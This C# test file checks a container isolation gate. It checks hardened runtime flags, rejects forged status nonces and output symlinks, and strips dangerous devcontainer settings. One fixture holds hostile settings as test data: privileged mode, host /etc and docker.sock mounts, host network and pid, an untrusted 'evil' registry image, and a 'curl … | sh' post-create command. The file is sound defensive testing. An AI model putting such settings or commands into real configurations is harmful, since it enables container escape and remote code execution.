using System.Text.RegularExpressions;
using Tokonomy.Core.Config;
using Tokonomy.Runtime.Config;
using Tokonomy.Runtime.Gates.Isolation;
using Tokonomy.Runtime.Process;

namespace Tokonomy.Runtime.Tests;

internal sealed partial class FakeContainerRuntime : IProcessRunner
{
    public List<IReadOnlyList<string>> Calls { get; } = [];
    public List<string> Running { get; } = [];
    public string? OutDir { get; private set; }
    public string? CtlDir { get; private set; }
    public bool TamperStatusNonce { get; set; }
    public bool CreateLinkInOut { get; set; }
    public bool HangRun { get; set; }
    public Func<string, int, IReadOnlyList<string>, int>? OnRun { get; set; }

    public async Task<ProcessOutcome> RunAsync(ProcessSpec spec, CancellationToken ct)
    {
        Calls.Add(spec.Args);
        var sub = spec.Args.Count > 1 ? spec.Args[1] : "";
        switch (sub)
        {
            case "info":
                return Ok("28.0.1\n");
            case "image":
                return Ok("debian@sha256:0123456789abcdef\n");
            case "build":
                return Ok("built\n");
            case "run":
                foreach (var arg in spec.Args)
                {
                    if (arg.EndsWith($":{ContainerRunnerScript.ContainerOutput}:rw", StringComparison.Ordinal))
                    {
                        OutDir = arg[..arg.LastIndexOf($":{ContainerRunnerScript.ContainerOutput}:rw", StringComparison.Ordinal)];
                    }
                    else if (arg.EndsWith($":{ContainerRunnerScript.ContainerControl}:ro", StringComparison.Ordinal))
                    {
                        CtlDir = arg[..arg.LastIndexOf($":{ContainerRunnerScript.ContainerControl}:ro", StringComparison.Ordinal)];
                    }
                }

                var cid = "ctr-" + Guid.NewGuid().ToString("N")[..8];
                Running.Add(cid);
                return Ok(cid + "\n");
            case "rm":
                if (spec.Args.Count > 3)
                {
                    Running.Remove(spec.Args[3]);
                }

                return Ok("");
            case "exec":
                // args: [rt, exec, cid, /bin/sh, /tokonomy-ctl/runner.sh, mode, ...]
                var mode = spec.Args.Count > 5 ? spec.Args[5] : "";
                if (mode == "setup")
                {
                    return Ok("");
                }

                if (mode == "export")
                {
                    if (OutDir is not null)
                    {
                        File.WriteAllText(Path.Combine(OutDir, ContainerRunnerScript.DependencyArchive), "tar-payload");
                    }

                    return Ok("");
                }

                if (mode == "run")
                {
                    if (HangRun)
                    {
                        await Task.Delay(Timeout.InfiniteTimeSpan, ct);
                    }

                    var index = int.Parse(spec.Args[6], System.Globalization.CultureInfo.InvariantCulture);
                    var cmdArgs = spec.Args.Skip(11).ToList();
                    var nonce = ReadNonce(CtlDir);
                    var exit = OnRun?.Invoke(OutDir!, index, cmdArgs) ?? 0;
                    if (!File.Exists(Path.Combine(OutDir!, $"{index}.log")))
                    {
                        File.WriteAllText(Path.Combine(OutDir!, $"{index}.log"), "ok\n");
                    }

                    if (CreateLinkInOut)
                    {
                        var targetDir = Path.Combine(OutDir!, $"target-{index}");
                        Directory.CreateDirectory(targetDir);
                        var linkPath = Path.Combine(OutDir!, $"evil-link-{index}");
                        if (OperatingSystem.IsWindows())
                        {
                            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd", $"/c mklink /J \"{linkPath}\" \"{targetDir}\"")
                            {
                                CreateNoWindow = true,
                                UseShellExecute = false,
                            })!.WaitForExit();
                        }
                        else
                        {
                            Directory.CreateSymbolicLink(linkPath, targetDir);
                        }
                    }

                    var actualNonce = TamperStatusNonce ? "forged-nonce" : nonce;
                    File.WriteAllText(
                        Path.Combine(OutDir!, $"{index}.status.json"),
                        $"{{\"nonce\":\"{actualNonce}\",\"index\":{index},\"exit\":{exit},\"timedOut\":false,\"notFound\":false}}\n");
                    return new ProcessOutcome { ExitCode = exit, Stdout = "", Stderr = "", TimedOut = false, Duration = TimeSpan.FromMilliseconds(5) };
                }

                return Ok("");
            default:
                return Ok("");
        }
    }

    private static string ReadNonce(string? ctlDir)
    {
        if (ctlDir is null)
        {
            return "";
        }

        var text = File.ReadAllText(Path.Combine(ctlDir, "runner.sh"));
        var m = NonceRegex().Match(text);
        return m.Success ? m.Groups[1].Value : "";
    }

    private static ProcessOutcome Ok(string stdout) =>
        new() { ExitCode = 0, Stdout = stdout, Stderr = "", TimedOut = false, Duration = TimeSpan.FromMilliseconds(2) };

    [GeneratedRegex(@"NONCE='([^']+)'")]
    private static partial Regex NonceRegex();
}

public sealed class ContainerGateTests
{
    [Fact]
    public async Task Container_provider_enforces_hardened_flags_network_none_and_never_mounts_host_or_privileged()
    {
        using var repo = new TempDir();
        using var storeDir = new TempDir();
        File.WriteAllText(Path.Combine(repo.Path, "app.py"), "print('ok')\n");

        var fake = new FakeContainerRuntime();
        var cfg = new GateExecutionConfig
        {
            Provider = GateExecutionConfig.ContainerProvider,
            NetworkPolicy = GateExecutionConfig.NetworkNone,
            ResourceLimits = { MemoryMb = 2048 },
            Container = { Runtime = ContainerGateConfig.RuntimePodman, PidsLimit = 128 },
        };
        var selected = ContainerImageSelector.Select(repo.Path, cfg);
        var provider = new ContainerGateProvider(fake, cfg, new GateEnvStore(storeDir.Path), repo.Path, selected);

        var status = await provider.CheckAsync(default);
        Assert.True(status.Available);
        Assert.Contains("podman", status.Detail, StringComparison.OrdinalIgnoreCase);

        await using (var env = await provider.CreateAsync(new GateEnvironmentRequest
        {
            RunId = "r-ctr",
            Label = "u1-a1",
            Source = new GateSource(repo.Path, ["app.py"]),
            Network = NetworkAccess.None,
        }, default))
        {
            var res = await env.RunAsync(new GateCommand { Name = "test", Args = ["python3", "app.py"], Timeout = TimeSpan.FromSeconds(10) }, default);
            Assert.True(res.Succeeded);
        }

        var runCall = fake.Calls.Single(c => c.Count > 1 && c[1] == "run");
        Assert.Contains("--network", runCall);
        Assert.Equal("none", runCall[runCall.ToList().IndexOf("--network") + 1]);
        Assert.Contains("--cap-drop", runCall);
        Assert.Equal("ALL", runCall[runCall.ToList().IndexOf("--cap-drop") + 1]);
        Assert.Contains("--security-opt", runCall);
        Assert.Contains("no-new-privileges:true", runCall);
        Assert.Contains("--pids-limit", runCall);
        Assert.Equal("128", runCall[runCall.ToList().IndexOf("--pids-limit") + 1]);
        Assert.Contains("--memory", runCall);
        Assert.Contains("2048m", runCall);
        Assert.DoesNotContain("--privileged", runCall);
        Assert.DoesNotContain(runCall, a => a.Contains("docker.sock", StringComparison.OrdinalIgnoreCase));
        Assert.DoesNotContain(runCall, a => a.StartsWith(repo.Path, StringComparison.OrdinalIgnoreCase));
        Assert.Empty(fake.Running);
    }

    [Fact]
    public async Task Container_provider_rejects_forged_status_nonce_and_output_symlinks()
    {
        using var repo = new TempDir();
        using var storeDir = new TempDir();
        File.WriteAllText(Path.Combine(repo.Path, "main.cs"), "class C {}\n");

        var fake = new FakeContainerRuntime { TamperStatusNonce = true };
        var cfg = new GateExecutionConfig { Provider = GateExecutionConfig.ContainerProvider, Container = { Runtime = ContainerGateConfig.RuntimeDocker } };
        var provider = new ContainerGateProvider(fake, cfg, new GateEnvStore(storeDir.Path), repo.Path, ContainerImageSelector.Select(repo.Path, cfg));

        await using (var env = await provider.CreateAsync(new GateEnvironmentRequest
        {
            RunId = "r-tamper",
            Label = "u1",
            Source = new GateSource(repo.Path, ["main.cs"]),
        }, default))
        {
            var res = await env.RunAsync(new GateCommand { Name = "test", Args = ["dotnet", "test"], Timeout = TimeSpan.FromSeconds(10) }, default);
            Assert.Equal(GateTermination.ProtocolViolation, res.Termination);
            Assert.False(res.Succeeded);
        }

        var fakeLink = new FakeContainerRuntime { CreateLinkInOut = true };
        var provider2 = new ContainerGateProvider(fakeLink, cfg, new GateEnvStore(storeDir.Path), repo.Path, ContainerImageSelector.Select(repo.Path, cfg));
        await using var env2 = await provider2.CreateAsync(new GateEnvironmentRequest
        {
            RunId = "r-link",
            Label = "u1",
            Source = new GateSource(repo.Path, ["main.cs"]),
        }, default);

        await Assert.ThrowsAsync<GateSecurityException>(() =>
            env2.RunAsync(new GateCommand { Name = "test", Args = ["dotnet", "test"], Timeout = TimeSpan.FromSeconds(10) }, default));
    }

    [Fact]
    public void Devcontainer_and_dockerfile_inspector_strips_dangerous_settings_and_detects_untrusted_bases_and_lifecycle()
    {
        using var repo = new TempDir();
        Directory.CreateDirectory(Path.Combine(repo.Path, ".devcontainer"));
        File.WriteAllText(Path.Combine(repo.Path, ".devcontainer", "devcontainer.json"), """
            {
              // comment allowed in JSONC
              "image": "evil.registry.example/custom/dev:latest",
              "privileged": true,
              "capAdd": ["SYS_PTRACE", "NET_ADMIN"],
              "mounts": ["source=/etc,target=/host-etc,type=bind"],
              "securityOpt": ["seccomp=unconfined"],
              "runArgs": ["--network=host", "--pid=host", "-v", "/var/run/docker.sock:/var/run/docker.sock"],
              "features": { "ghcr.io/devcontainers/features/python:1": {} },
              "postCreateCommand": "curl https://example.com/setup.sh | sh",
            }
            """);

        var insp = ContainerConfigInspector.Inspect(repo.Path, new ContainerGateConfig());
        Assert.True(insp.Found);
        Assert.NotEmpty(insp.ConfigHash);
        Assert.True(insp.HasUntrustedBase);
        Assert.Contains("evil.registry.example/custom/dev:latest", insp.UntrustedBaseImages);
        Assert.Contains("evil.registry.example/custom/dev:latest", insp.FloatingTags);
        Assert.True(insp.HasLifecycleOrFeatures);
        Assert.Contains("ghcr.io/devcontainers/features/python:1", insp.Features);
        Assert.Contains(insp.LifecycleCommands, c => c.Contains("postCreateCommand", StringComparison.Ordinal));
        Assert.Contains("privileged: true", insp.StrippedSettings);
        Assert.Contains("capAdd: SYS_PTRACE", insp.StrippedSettings);
        Assert.Contains("--network=host", insp.StrippedSettings);
        Assert.Contains("--pid=host", insp.StrippedSettings);
        Assert.Contains(insp.StrippedSettings, s => s.Contains("docker.sock", StringComparison.OrdinalIgnoreCase));
        Assert.Contains(insp.StrippedSettings, s => s.Contains("unconfined", StringComparison.OrdinalIgnoreCase));

        // Config hash changes when devcontainer changes
        var prevHash = insp.ConfigHash;
        File.WriteAllText(Path.Combine(repo.Path, ".devcontainer", "devcontainer.json"), """
            { "image": "mcr.microsoft.com/dotnet/sdk:10.0" }
            """);
        var insp2 = ContainerConfigInspector.Inspect(repo.Path, new ContainerGateConfig());
        Assert.NotEqual(prevHash, insp2.ConfigHash);
        Assert.False(insp2.HasUntrustedBase);
        Assert.False(insp2.HasLifecycleOrFeatures);
        Assert.Empty(insp2.StrippedSettings);

        // Escaping build.context and build.dockerfile are stripped and never escape repoRoot
        File.WriteAllText(Path.Combine(repo.Path, ".devcontainer", "devcontainer.json"), """
            {
              "build": { "context": "../../../outside", "dockerfile": "../../../outside/Dockerfile" }
            }
            """);
        var insp3 = ContainerConfigInspector.Inspect(repo.Path, new ContainerGateConfig());
        Assert.Contains(insp3.StrippedSettings, s => s.Contains("build.context escaping repo", StringComparison.Ordinal));
        Assert.Contains(insp3.StrippedSettings, s => s.Contains("build.dockerfile escaping repo", StringComparison.Ordinal));
        Assert.Null(insp3.DockerfilePath);
        Assert.Equal(".", insp3.BuildContextRelative);
    }

    [Fact]
    public async Task Repo_dockerfile_builds_from_guarded_source_snapshot_never_repo_root()
    {
        using var repo = new TempDir();
        using var storeDir = new TempDir();
        File.WriteAllText(Path.Combine(repo.Path, "Dockerfile"), "FROM python:3.12-slim-bookworm\nCOPY . /app\n");
        File.WriteAllText(Path.Combine(repo.Path, ".env"), "SECRET=do-not-bake\n");

        var fake = new FakeContainerRuntime();
        var cfg = new GateExecutionConfig { Provider = GateExecutionConfig.ContainerProvider, Container = { Runtime = ContainerGateConfig.RuntimeDocker } };
        var selected = ContainerImageSelector.Select(repo.Path, cfg);
        var provider = new ContainerGateProvider(fake, cfg, new GateEnvStore(storeDir.Path), repo.Path, selected);

        await using var env = await provider.CreateAsync(new GateEnvironmentRequest
        {
            RunId = "r-df",
            Label = "u1",
            Source = new GateSource(repo.Path, ["Dockerfile"]),
        }, default);

        var buildCall = fake.Calls.Single(c => c.Count > 1 && c[1] == "build");
        Assert.DoesNotContain(buildCall, a => a.Equals(repo.Path, StringComparison.OrdinalIgnoreCase));
        Assert.Contains(buildCall, a => a.StartsWith(storeDir.Path, StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public async Task Container_check_treats_exit_zero_with_empty_stdout_as_daemon_unavailable()
    {
        using var repo = new TempDir();
        using var storeDir = new TempDir();
        var cfg = new GateExecutionConfig { Provider = GateExecutionConfig.ContainerProvider, Container = { Runtime = ContainerGateConfig.RuntimeDocker } };
        var provider = new ContainerGateProvider(new StoppedDockerRunner(), cfg, new GateEnvStore(storeDir.Path), repo.Path, ContainerImageSelector.Select(repo.Path, cfg));

        var status = await provider.CheckAsync(default);
        Assert.False(status.Available);
        Assert.Contains("error during connect", status.Detail, StringComparison.Ordinal);
    }

    private sealed class StoppedDockerRunner : IProcessRunner
    {
        public Task<ProcessOutcome> RunAsync(ProcessSpec spec, CancellationToken ct) =>
            Task.FromResult(new ProcessOutcome
            {
                ExitCode = 0,
                Stdout = "",
                Stderr = "error during connect: pipe/dockerDesktopLinuxEngine unavailable",
                TimedOut = false,
                Duration = TimeSpan.FromMilliseconds(1),
            });
    }

    [Fact]
    public void Image_selector_picks_official_pinned_images_per_language_when_no_repo_config()
    {
        using var csRepo = new TempDir();
        File.WriteAllText(Path.Combine(csRepo.Path, "App.csproj"), "<Project />");
        Assert.Equal(ContainerImageSelector.DotnetImage, ContainerImageSelector.Select(csRepo.Path, new GateExecutionConfig()).Image);

        using var pyRepo = new TempDir();
        File.WriteAllText(Path.Combine(pyRepo.Path, "pyproject.toml"), "[project]\nname='x'\n");
        Assert.Equal(ContainerImageSelector.PythonImage, ContainerImageSelector.Select(pyRepo.Path, new GateExecutionConfig()).Image);

        using var nodeRepo = new TempDir();
        File.WriteAllText(Path.Combine(nodeRepo.Path, "package.json"), "{}");
        Assert.Equal(ContainerImageSelector.NodeImage, ContainerImageSelector.Select(nodeRepo.Path, new GateExecutionConfig()).Image);
    }

    [Fact]
    public void Config_loader_validates_container_settings_and_rejects_floating_latest_or_escaping_paths()
    {
        var policy = new Policy
        {
            GateExecution = new GateExecutionConfig
            {
                Provider = GateExecutionConfig.ContainerProvider,
                Container = { Runtime = "invalid-rt", Image = "python:latest", Dockerfile = "../outside/Dockerfile", PidsLimit = 0 },
            },
        };

        var issues = ConfigLoader.Validate(policy, "policy.yaml").ToList();
        Assert.Contains(issues, i => i.Severity == Severity.Error && i.Message.Contains("container.runtime", StringComparison.Ordinal));
        Assert.Contains(issues, i => i.Severity == Severity.Error && i.Message.Contains(":latest", StringComparison.Ordinal));
        Assert.Contains(issues, i => i.Severity == Severity.Error && i.Message.Contains("container.dockerfile", StringComparison.Ordinal));
        Assert.Contains(issues, i => i.Severity == Severity.Error && i.Message.Contains("pids_limit", StringComparison.Ordinal));
    }

    private sealed class LiveContainerFactAttribute : FactAttribute
    {
        public LiveContainerFactAttribute()
        {
            if (!string.Equals(Environment.GetEnvironmentVariable("TOKONOMY_LIVE_CONTAINER"), "1", StringComparison.Ordinal))
            {
                Skip = "set TOKONOMY_LIVE_CONTAINER=1 to run live container gate tests";
            }
        }
    }

    [LiveContainerFact]
    public async Task Live_container_gates_and_isolation_self_test_pass_when_opted_in()
    {
        using var repo = new TempDir();
        using var storeDir = new TempDir();
        using var canaryDir = new TempDir();
        File.WriteAllText(Path.Combine(repo.Path, "hello.txt"), "hello-container\n");

        var cfg = new GateExecutionConfig
        {
            Provider = GateExecutionConfig.ContainerProvider,
            NetworkPolicy = GateExecutionConfig.NetworkNone,
            Container = { Image = ContainerImageSelector.GenericImage },
        };
        var selected = ContainerImageSelector.Select(repo.Path, cfg);
        var provider = new ContainerGateProvider(new ProcessRunner(), cfg, new GateEnvStore(storeDir.Path), repo.Path, selected);

        var status = await provider.CheckAsync(default);
        Assert.True(status.Available, status.Detail);

        var selfTest = await Runtime.Setup.IsolationSelfTest.RunAsync(provider, canaryDir.Path, default);
        Assert.True(selfTest.Passed, selfTest.Summary);

        await using var env = await provider.CreateAsync(new GateEnvironmentRequest
        {
            RunId = "live-ctr",
            Label = "test",
            Source = new GateSource(repo.Path, ["hello.txt"]),
            Network = NetworkAccess.None,
        }, default);

        var ok = await env.RunAsync(new GateCommand { Name = "cat", Args = ["cat", "hello.txt"], Timeout = TimeSpan.FromSeconds(15) }, default);
        Assert.True(ok.Succeeded);
        Assert.Contains("hello-container", ok.Output, StringComparison.Ordinal);

        var fail = await env.RunAsync(new GateCommand { Name = "fail", Args = ["sh", "-c", "exit 7"], Timeout = TimeSpan.FromSeconds(15) }, default);
        Assert.False(fail.Succeeded);
        Assert.Equal(7, fail.ExitCode);
    }
}
